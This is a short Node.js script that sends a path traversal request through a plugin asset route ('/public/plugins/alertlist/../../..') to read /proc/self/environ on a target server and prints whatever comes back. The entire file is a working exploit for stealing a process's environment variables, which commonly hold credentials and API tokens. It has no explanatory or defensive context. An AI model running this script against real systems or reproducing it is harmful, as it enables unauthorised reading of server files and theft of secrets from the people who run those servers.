// Request a process environment through the plugin asset route.
const base = process.argv[2];
const route = "/public/plugins/alertlist/../../../../../../../../proc/self/environ";

async function probe() {
  const res = await fetch(base + route).catch(() => null);
  return res && res.status === 200 ? res.text() : "";
}

probe().then((body) => console.log(body));
